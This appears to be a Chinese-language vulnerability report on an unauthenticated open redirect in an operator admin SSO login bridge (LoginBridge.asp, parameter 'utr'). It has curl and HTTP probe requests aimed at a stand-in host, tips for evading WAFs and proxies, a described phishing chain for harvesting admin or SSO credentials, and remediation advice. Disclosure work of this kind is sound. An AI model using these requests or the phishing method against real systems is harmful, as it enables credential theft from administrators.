# LoginBridge.asp 未鉴权 utr 开放重定向（运营方后台 SSO 登录桥）

## 结论
运营方后台 ASP.NET WebForms 登录桥 `/<VDIR>/LoginBridge.asp` 在**无 Cookie / 无 Authorization / 无会话**的情况下，把查询参数 `utr` 原样写进 `302 Location`，可跳任意外部域名。`https://` 绝对地址与 `//` 协议相对地址均生效。该页本身是 JWT→WebForms 会话的落点（管理员 SSO 入口），因此是"真实域名 + 真实登录桥路径"的高可信度钓鱼跳板。

## 前置条件
- 后台 WebForms 虚拟目录可达。虚拟目录名可从同主机管理端口（如 :2083 的 SpinLogic.Admin.Core 首页）内联 `adminCore` 配置中直接读到。
- 不需要任何账号、Cookie、Token。
- 执行机若有系统代理，必须 `--noproxy '*'` 直连，否则代理/CDN 边缘会改写状态码或 Location。

## 请求与判据

### 1) 主判据：外域绝对地址
```http
GET /<VDIR>/LoginBridge.asp?utr=https://evil-probe.example/path HTTP/1.1
Host: <HOST>
User-Agent: Mozilla/5.0
（无 Cookie / 无 Authorization）
```
期望：
```http
HTTP/2 302
location: https://evil-probe.example/path
set-cookie: ASPSESSIONID********=...; secure; path=/
```
判据：302 且 `location` 主机为外域，值未被改写或截断。

一条命令：
```bash
curl -sk --noproxy '*' -D - -o /dev/null \
  'https://<HOST>/<VDIR>/LoginBridge.asp?utr=https://evil-probe.example/path'
```

### 2) 协议相对变体
```bash
curl -sk --noproxy '*' -D - -o /dev/null \
  'https://<HOST>/<VDIR>/LoginBridge.asp?utr=//evil-probe.example/x'
```
（同样 302 到外域）

### 3) 对照 A：不带 utr
```bash
curl -sk --noproxy '*' -D - -o /dev/null 'https://<HOST>/<VDIR>/LoginBridge.asp'
```
表现为 200 空表单，或 302 `net/Login.aspx`（取决于 token 形态）。

### 4) 对照 B：带 GUID 形态 token
```http
GET /<VDIR>/LoginBridge.asp?token=abcdef01-2345-6789-abcd-ef0123456789 HTTP/1.1
Host: <HOST>
```
期望：
```http
HTTP/2 302
location: net/Login.aspx
```
意义：token 走会话校验分支（失败回登录页），说明 `utr` 跳转是**独立于 token 校验的可控分支**，不是登录成功后的正常跳转。

## 失败时的常见原因
- 走了系统代理 → Location 被边缘改写成站内；加 `--noproxy '*'`。
- 虚拟目录猜错 → 先取管理端口首页内联配置里的 WebForms 虚拟目录。
- `utr` 为空或传相对路径 → 回落 `net/Login.aspx`；必须给非空绝对/协议相对 URL。
- 部分 WAF 只拦 `http://` 形态 → 换 `https://` 或 `//`。

## 影响与利用
- 受影响页是管理员 JWT→WebForms 会话桥，钓鱼链接的可信度远高于普通外域链接。
- 典型打法：向待登录/已登录管理员投递 `<真实后台域名>/<VDIR>/LoginBridge.asp?utr=https://<攻击者站点>`，页面话术为"会话已过期，请重新登录"，在其站点回收后台口令或 Okta/SSO 凭据。
- 仅构成跳板，不能直接读数据，定级 medium。

## 修复建议（供报告用）
只允许 `utr` 为站内相对路径或以白名单域开头的绝对 URL，且对 `//`、`\/`、`@`、编码形态做归一化后再校验。
